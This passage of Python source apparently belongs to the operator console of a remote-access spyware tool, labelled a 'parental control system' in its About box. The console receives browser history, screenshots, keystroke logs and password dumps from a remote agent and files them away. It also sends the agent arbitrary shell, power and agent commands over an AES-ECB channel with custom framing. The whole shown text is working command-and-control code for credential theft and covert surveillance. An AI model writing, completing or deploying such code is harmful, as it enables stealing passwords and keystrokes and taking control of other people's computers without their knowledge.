                data = conn.recv(4096)
                if not data:
                    self.log(f"Connection closed, received {total_decrypted}/{size} bytes", "WARNING")
                    break
                buffer += data
                
                while b"<-Brother|" in buffer:
                    end_marker = b"<-Brother|"
                    end_pos = buffer.find(end_marker) + len(end_marker)
                    
                    chunk = buffer[:end_pos]
                    buffer = buffer[end_pos:]
                    
                    try:
                        chunk_str = chunk.decode()
                        if self.check_if_message_is_valid(chunk_str):
                            readable_chunk = self.convert_to_readable_message(chunk_str)
                            decrypted_chunk = self.decrypt(readable_chunk.encode(), symmetric_key)
                            decrypted_output += decrypted_chunk
                            total_decrypted += len(decrypted_chunk)
                            
                            # Log progress every 50KB
                            if total_decrypted % 51200 < len(decrypted_chunk):
                                self.log(f"Progress: {total_decrypted}/{size} bytes ({100*total_decrypted/size:.1f}%)", "DEBUG")
                    except Exception as e:
                        self.log(f"Chunk decrypt error: {e}", "ERROR")
                        break
                        
                    if total_decrypted >= size:
                        break
            
            self.log(f"Final decrypted size: {len(decrypted_output)} bytes (expected: {size})", "DEBUG")
            
            # Verify size
            if len(decrypted_output) != size:
                self.log(f"Size mismatch! Received {len(decrypted_output)}, expected {size}", "WARNING")
            
            # Process protobuf based on type
            self.process_protobuf_message(protobuf_type, decrypted_output)
            
        except Exception as e:
            self.log(f"Protobuf handler error: {e}", "ERROR")
            import traceback
            self.log(traceback.format_exc(), "ERROR")
            
    def process_protobuf_message(self, msg_type, data):
        """Process received protobuf message"""
        try:
            if msg_type == "SimpleStringOutput":
                output = Serialize_pb2.SimpleStringOutput()
                output.ParseFromString(data)
                self.log(f"SimpleStringOutput: {output.Output}")
                self.log_activity(f"Message: {output.Output}")
                
            elif msg_type == "HistoryDumpOutput":
                output = Serialize_pb2.HistoryDumpOutput()
                output.ParseFromString(data)
                
                # Save history file
                browser_dir = os.path.join(self.current_dir, output.BrowserName)
                profile_dir = os.path.join(browser_dir, output.UserProfile)
                history_dir = os.path.join(profile_dir, "History Dumps")
                
                os.makedirs(history_dir, exist_ok=True)
                
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                dump_dir = os.path.join(history_dir, timestamp)
                os.makedirs(dump_dir, exist_ok=True)
                
                history_file = os.path.join(dump_dir, "HistoryDump.sqlite")
                with open(history_file, "wb") as f:
                    f.write(output.HistoryFile)
                    
                self.log(f"History dump saved: {output.BrowserName}/{output.UserProfile}")
                self.log_activity(f"Browser history received ({len(output.HistoryFile)} bytes)")
                self.refresh_data_tree()
                
            elif msg_type == "ScreenShotOutput":
                output = Serialize_pb2.ScreenShotOutput()
                output.ParseFromString(data)
                
                self.log(f"Parsing screenshot protobuf, size: {len(output.ScreenshotFile)} bytes", "DEBUG")
                
                # Save screenshot
                screenshot_dir = os.path.join(self.current_dir, "Screenshots")
                os.makedirs(screenshot_dir, exist_ok=True)
                
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                screenshot_file = os.path.join(screenshot_dir, f"screenshot_{timestamp}.png")
                
                try:
                    with open(screenshot_file, "wb") as f:
                        f.write(output.ScreenshotFile)
                    
                    self.log(f"✅ Screenshot saved: {screenshot_file}")
                    self.log_activity(f"Screenshot received ({len(output.ScreenshotFile)} bytes)")
                    self.message_queue.put(("status", f"Screenshot saved ({len(output.ScreenshotFile)} bytes)"))
                    self.refresh_data_tree()
                except Exception as e:
                    self.log(f"Failed to save screenshot: {e}", "ERROR")
                    self.log(f"Attempted path: {screenshot_file}", "ERROR")
                
            elif msg_type == "KeyLoggerOutput":
                output = Serialize_pb2.KeyLoggerOutput()
                output.ParseFromString(data)
                
                # Save keylog
                date_str = datetime.today().strftime('%Y-%m-%d')
                keylog_dir = os.path.join(self.current_dir, "KeyLogs", date_str)
                os.makedirs(keylog_dir, exist_ok=True)
                
                keylog_file = os.path.join(keylog_dir, f"{output.WindowTitle}.txt")
                with open(keylog_file, "a") as f:
                    f.write(output.Log)
                    
                self.log(f"Keylog saved: {output.WindowTitle}")
                self.log_activity(f"Keylog received from '{output.WindowTitle}'")
                self.refresh_data_tree()
                
            elif msg_type == "PasswordDumpOutput":
                output = Serialize_pb2.PasswordDumpOutput()
                output.ParseFromString(data)
                
                # Save password dump
                date_str = datetime.today().strftime('%Y-%m-%d')
                pwd_dir = os.path.join(self.current_dir, "PasswordDumps", date_str)
                os.makedirs(pwd_dir, exist_ok=True)
                
                pwd_file = os.path.join(pwd_dir, "Dump.txt")
                with open(pwd_file, "w") as f:
                    f.write(output.PasswordDumpString)
                    
                self.log(f"Password dump saved")
                self.log_activity(f"Password dump received")
                self.refresh_data_tree()
                
        except Exception as e:
            self.log(f"Protobuf processing error: {e}", "ERROR")
            
    def send_command(self):
        """Send command to agent"""
        if not self.current_connection or not self.symmetric_key:
            messagebox.showwarning("Warning", "No active connection to agent")
            return
            
        try:
            cmd_type = self.cmd_type_var.get()
            cmd_param = self.cmd_entry.get()
            
            if not cmd_param:
                messagebox.showwarning("Warning", "Please enter a command")
                return
                
            self.send_command_internal(cmd_type, cmd_param)
            
            # Clear entry
            self.cmd_entry.delete(0, tk.END)
            
            # Log
            self.log(f"Sent command: {cmd_type}:{cmd_param}")
            self.log_activity(f"Command sent: {cmd_type}:{cmd_param}")
            
        except Exception as e:
            self.log(f"Failed to send command: {e}", "ERROR")
            messagebox.showerror("Error", f"Failed to send command:\n{e}")
            
    def send_command_internal(self, cmd_type, cmd_param):
        """Internal command sending"""
        import time
        cmd_id = int(time.time()) % 10000
        
        self.log(f"🚀 Sending command: Type={cmd_type}, Param={cmd_param}, ID={cmd_id}", "DEBUG")
        
        if cmd_type == "cmd":
            msg = b"INTERRUPT_OBEY_TO_SERVER<|:|>" + str(cmd_id).encode() + b"<|:|>" + cmd_param.encode()
        elif cmd_type == "Power":
            msg = b"INTERRUPT_POWER<|:|>" + cmd_param.encode()
        elif cmd_type == "Agent":
            msg = b"INTERRUPT_AGENT<|:|>" + cmd_param.encode()
        else:
            raise ValueError(f"Invalid command type: {cmd_type}")
        
        self.log(f"📤 Command message: {msg[:100]}...", "DEBUG")
        
        encrypted = self.encrypt(msg, self.symmetric_key)
        self.current_connection.send(
            self.convert_to_client_readable_message(encrypted).decode().encode('utf-8')
        )
        
        self.log(f"✅ Command sent successfully (ID: {cmd_id})", "DEBUG")
        
    def quick_command(self, cmd_string):
        """Execute quick command"""
        cmd_type, cmd_param = cmd_string.split(":", 1)
        self.cmd_type_var.set(cmd_type)
        self.cmd_entry.delete(0, tk.END)
        self.cmd_entry.insert(0, cmd_param)
        self.send_command()
        
    def load_rules(self):
        """Load rules from file"""
        from tkinter import filedialog
        
        filename = filedialog.askopenfilename(
            title="Load Rules",
            filetypes=[("XML files", "*.xml"), ("Text files", "*.txt"), ("All files", "*.*")]
        )
        
        if filename:
            try:
                with open(filename, "r") as f:
                    rules = f.read()
                    self.rules_editor.delete("1.0", tk.END)
                    self.rules_editor.insert("1.0", rules)
                    
                self.log(f"Rules loaded from {filename}")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to load rules:\n{e}")
                
    def save_rules(self):
        """Save rules to file"""
        from tkinter import filedialog
        
        filename = filedialog.asksaveasfilename(
            title="Save Rules",
            defaultextension=".xml",
            filetypes=[("XML files", "*.xml"), ("Text files", "*.txt"), ("All files", "*.*")]
        )
        
        if filename:
            try:
                rules = self.rules_editor.get("1.0", tk.END)
                with open(filename, "w") as f:
                    f.write(rules)
                    
                self.log(f"Rules saved to {filename}")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to save rules:\n{e}")
                
    def send_rules(self):
        """Send current rules to agent"""
        if not self.current_connection or not self.symmetric_key:
            messagebox.showwarning("Warning", "No active connection to agent")
            return
            
        try:
            rules = self.rules_editor.get("1.0", tk.END).strip()
            
            if not rules:
                messagebox.showwarning("Warning", "No rules to send")
                return
                
            # Send rules as command
            self.current_connection.send(
                self.convert_to_client_readable_message(
                    self.encrypt(rules.encode('utf-8'), self.symmetric_key)
                ).decode().encode('utf-8')
            )
            
            self.log("Rules sent to agent")
            self.log_activity("Updated rules sent to agent")
            messagebox.showinfo("Success", "Rules sent successfully")
            
        except Exception as e:
            self.log(f"Failed to send rules: {e}", "ERROR")
            messagebox.showerror("Error", f"Failed to send rules:\n{e}")
            
    def clear_rules(self):
        """Clear rules editor"""
        if messagebox.askyesno("Confirm", "Clear all rules?"):
            self.rules_editor.delete("1.0", tk.END)
            
    def open_data_folder(self):
        """Open data folder in file explorer"""
        import subprocess
        import platform
        
        try:
            if platform.system() == "Windows":
                os.startfile(self.current_dir)
            elif platform.system() == "Darwin":
                subprocess.Popen(["open", self.current_dir])
            else:
                subprocess.Popen(["xdg-open", self.current_dir])
        except Exception as e:
            messagebox.showerror("Error", f"Failed to open folder:\n{e}")
            
    def create_data_folders(self):
        """Create data folders if they don't exist"""
        folders = ["Screenshots", "KeyLogs", "PasswordDumps", "Versions"]
        created = []
        
        for folder in folders:
            folder_path = os.path.join(self.current_dir, folder)
            if not os.path.exists(folder_path):
                try:
                    os.makedirs(folder_path)
                    created.append(folder)
                except Exception as e:
                    self.log(f"Failed to create folder {folder}: {e}", "ERROR")
        
        if created:
            messagebox.showinfo(
                "Folders Created",
                f"Created folders:\n" + "\n".join(f"• {f}" for f in created)
            )
            self.log(f"Created folders: {', '.join(created)}")
            self.refresh_data_tree()
        else:
            messagebox.showinfo("Info", "All data folders already exist")
    
    def refresh_data_tree(self):
        """Refresh the data tree"""
        # Clear existing items
        for item in self.data_tree.get_children():
            self.data_tree.delete(item)
            
        # Only scan specific data directories (not Python files)
        data_folders = ["Screenshots", "KeyLogs", "PasswordDumps"]
        total_files = 0
        folders_found = 0
        
        for folder in data_folders:
            folder_path = os.path.join(self.current_dir, folder)
            if os.path.exists(folder_path):
                folders_found += 1
                # Add main folder
                folder_node = self.data_tree.insert(
                    "",
                    "end",
                    text=folder,
                    values=("Folder", "", "", "Data Folder")
                )
                # Scan contents and count files
                file_count = self.scan_directory_and_count(folder_path, folder_node)
                total_files += file_count
        
        # Also scan for browser history folders (any folder that's not in our known list)
        try:
            for item in os.listdir(self.current_dir):
                item_path = os.path.join(self.current_dir, item)
                if os.path.isdir(item_path):
                    # Check if it's a browser folder (not Screenshots, KeyLogs, etc.)
                    if item not in data_folders and not item.startswith("Versions") and not item.startswith(".") and not item.endswith(".py"):
                        # This might be a browser folder
                        # Check if it has the expected structure
                        if self.is_browser_folder(item_path):
                            folders_found += 1
                            browser_node = self.data_tree.insert(
                                "",
                                "end",
                                text=f"{item} (Browser)",
                                values=("Folder", "", "", "Browser History")
                            )
                            file_count = self.scan_directory_and_count(item_path, browser_node)
                            total_files += file_count
        except Exception as e:
            self.log(f"Error scanning for browser folders: {e}", "WARNING")
        
        # Update status label
        if folders_found == 0:
            self.data_status_label.config(
                text="⚠️ No data folders found - Click 'Create Folders' to set up",
                foreground="orange"
            )
        elif total_files == 0:
            self.data_status_label.config(
                text="📭 No data received yet - Waiting for agent activity",
                foreground="gray"
            )
        else:
            self.data_status_label.config(
                text=f"✅ {total_files} file(s) in {folders_found} folder(s)",
                foreground="green"
            )
    
    def scan_directory_and_count(self, path, parent):
        """Recursively scan directory, add to tree, and return file count"""
        file_count = 0
        try:
            for item in sorted(os.listdir(path)):
                item_path = os.path.join(path, item)
                
                if os.path.isdir(item_path):
                    # Add folder
                    node = self.data_tree.insert(
                        parent,
                        "end",
                        text=item,
                        values=("Folder", "", "", "")
                    )
                    file_count += self.scan_directory_and_count(item_path, node)
                else:
                    # Only show actual data files, not source code
                    if self.is_data_file(item):
                        # Add file
                        file_size = os.path.getsize(item_path)
                        file_time = datetime.fromtimestamp(os.path.getmtime(item_path))
                        
                        # Determine file type
                        file_ext = os.path.splitext(item)[1].lower()
                        file_type = {
                            '.png': 'Screenshot',
                            '.jpg': 'Screenshot',
                            '.jpeg': 'Screenshot',
                            '.txt': 'Text Log',
                            '.sqlite': 'History DB',
                            '.db': 'Database'
                        }.get(file_ext, 'Data File')
                        
                        self.data_tree.insert(
                            parent,
                            "end",
                            text=item,
                            values=(
                                file_type,
                                file_time.strftime("%Y-%m-%d %H:%M:%S"),
                                self.format_file_size(file_size),
                                ""
                            )
                        )
                        file_count += 1
        except Exception as e:
            self.log(f"Scan directory error in {path}: {e}", "ERROR")
        
        return file_count
    
    def is_browser_folder(self, path):
        """Check if a folder looks like a browser history folder"""
        try:
            # Browser folders typically have profile subdirectories
            # and those contain "History Dumps" folders
            for item in os.listdir(path):
                item_path = os.path.join(path, item)
                if os.path.isdir(item_path):
                    history_dumps = os.path.join(item_path, "History Dumps")
                    if os.path.exists(history_dumps):
                        return True
        except:
            pass
        return False
    
    def is_data_file(self, filename):
        """Check if file is actual data (not source code or temp files)"""
        # Explicitly ignore Python files and other source code
        if filename.endswith(('.py', '.pyc', '.pyo', '.pyd')):
            return False
        
        # Ignore common non-data files
        ignore_patterns = [
            '.py', '.pyc', '.pyo', '.pyd',  # Python
            '.so', '.dll', '.dylib',         # Libraries
            '.exe', '.bat', '.sh', '.cmd',   # Executables
            '.md', '.rst', '.txt~',          # Documentation/temp
            '.git', '.gitignore',            # Git files
            '__pycache__',                   # Python cache
        ]
        
        # Check against ignore patterns
        for pattern in ignore_patterns:
            if filename.endswith(pattern) or pattern in filename:
                return False
        
        # List of file extensions we want to show (whitelist approach)
        data_extensions = [
            '.png', '.jpg', '.jpeg', '.gif', '.bmp',  # Images
            '.txt', '.log',                            # Text logs (but not .py or .md)
            '.sqlite', '.db', '.sqlite3',              # Databases
            '.json', '.xml', '.csv',                   # Data formats (from agent)
        ]
        
        file_ext = os.path.splitext(filename)[1].lower()
        
        # Only show if it's in our data extensions list
        if file_ext in data_extensions:
            # Additional check: if it's .txt, make sure it's not a readme or similar
            if file_ext == '.txt':
                lower_name = filename.lower()
                if any(x in lower_name for x in ['readme', 'license', 'requirements']):
                    return False
            return True
        
        return False
    
    def format_file_size(self, size_bytes):
        """Format file size in human-readable format"""
        if size_bytes < 1024:
            return f"{size_bytes} bytes"
        elif size_bytes < 1024 * 1024:
            return f"{size_bytes / 1024:.1f} KB"
        elif size_bytes < 1024 * 1024 * 1024:
            return f"{size_bytes / (1024 * 1024):.1f} MB"
        else:
            return f"{size_bytes / (1024 * 1024 * 1024):.1f} GB"
            
    def clear_logs(self):
        """Clear server logs"""
        if messagebox.askyesno("Confirm", "Clear all logs?"):
            self.server_log.delete("1.0", tk.END)
            
    def save_logs(self):
        """Save logs to file"""
        from tkinter import filedialog
        
        filename = filedialog.asksaveasfilename(
            title="Save Logs",
            defaultextension=".log",
            filetypes=[("Log files", "*.log"), ("Text files", "*.txt"), ("All files", "*.*")]
        )
        
        if filename:
            try:
                logs = self.server_log.get("1.0", tk.END)
                with open(filename, "w") as f:
                    f.write(logs)
                    
                messagebox.showinfo("Success", f"Logs saved to {filename}")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to save logs:\n{e}")
                
    def filter_logs(self):
        """Filter logs by level"""
        # TODO: Implement log filtering
        pass
        
    def show_settings(self):
        """Show settings dialog"""
        settings_win = tk.Toplevel(self.root)
        settings_win.title("Settings")
        settings_win.geometry("400x300")
        
        ttk.Label(settings_win, text="Settings coming soon...").pack(pady=20)
        
    def show_about(self):
        """Show about dialog"""
        about_text = """
Monitoring Server Control Panel
Version 1.1

A professional monitoring and parental control system
with encrypted communication and rule-based automation.

© 2025 All Rights Reserved
"""
        messagebox.showinfo("About", about_text)
        
    def on_closing(self):
        """Handle window closing"""
        if self.server_running:
            if messagebox.askyesno("Confirm", "Server is running. Stop and exit?"):
                self.stop_server()
                self.root.destroy()
        else:
            self.root.destroy()
            
    # Encryption/Decryption methods
    def encrypt(self, plaintext, key):
        """Encrypt data with AES"""
        cipher = Cipher(algorithms.AES(key), modes.ECB(), backend=default_backend())
        encryptor = cipher.encryptor()
        padder = PKCS7(algorithms.AES.block_size).padder()
        padded_data = padder.update(plaintext) + padder.finalize()
        ciphertext = encryptor.update(padded_data) + encryptor.finalize()
        return base64.b64encode(ciphertext)
        
    def decrypt(self, ciphertext, key):
        """Decrypt data with AES"""
        cipher = Cipher(algorithms.AES(key), modes.ECB(), backend=default_backend())
        decryptor = cipher.decryptor()
        decodedciphertext = base64.b64decode(ciphertext)
        padded_data = decryptor.update(decodedciphertext) + decryptor.finalize()
        unpadder = PKCS7(algorithms.AES.block_size).unpadder()
        plaintext = unpadder.update(padded_data) + unpadder.finalize()
        return plaintext
        
    def check_if_message_is_valid(self, msg):
        """Check if message has valid protocol markers"""
        return msg.startswith("|Little->") and msg.endswith("<-Brother|")
        
    def convert_to_readable_message(self, msg):
        """Remove protocol markers"""
        return msg[9:len(msg)-10]
        
    def convert_to_client_readable_message(self, msg):
        """Add protocol markers"""
        if isinstance(msg, str):
            return "|Little->" + msg + "<-Brother|"
        else:
            return b"|Little->" + msg + b"<-Brother|"


def main():
    root = tk.Tk()
    app = MonitoringServerGUI(root)
    root.protocol("WM_DELETE_WINDOW", app.on_closing)
    root.mainloop()


if __name__ == "__main__":
    main()
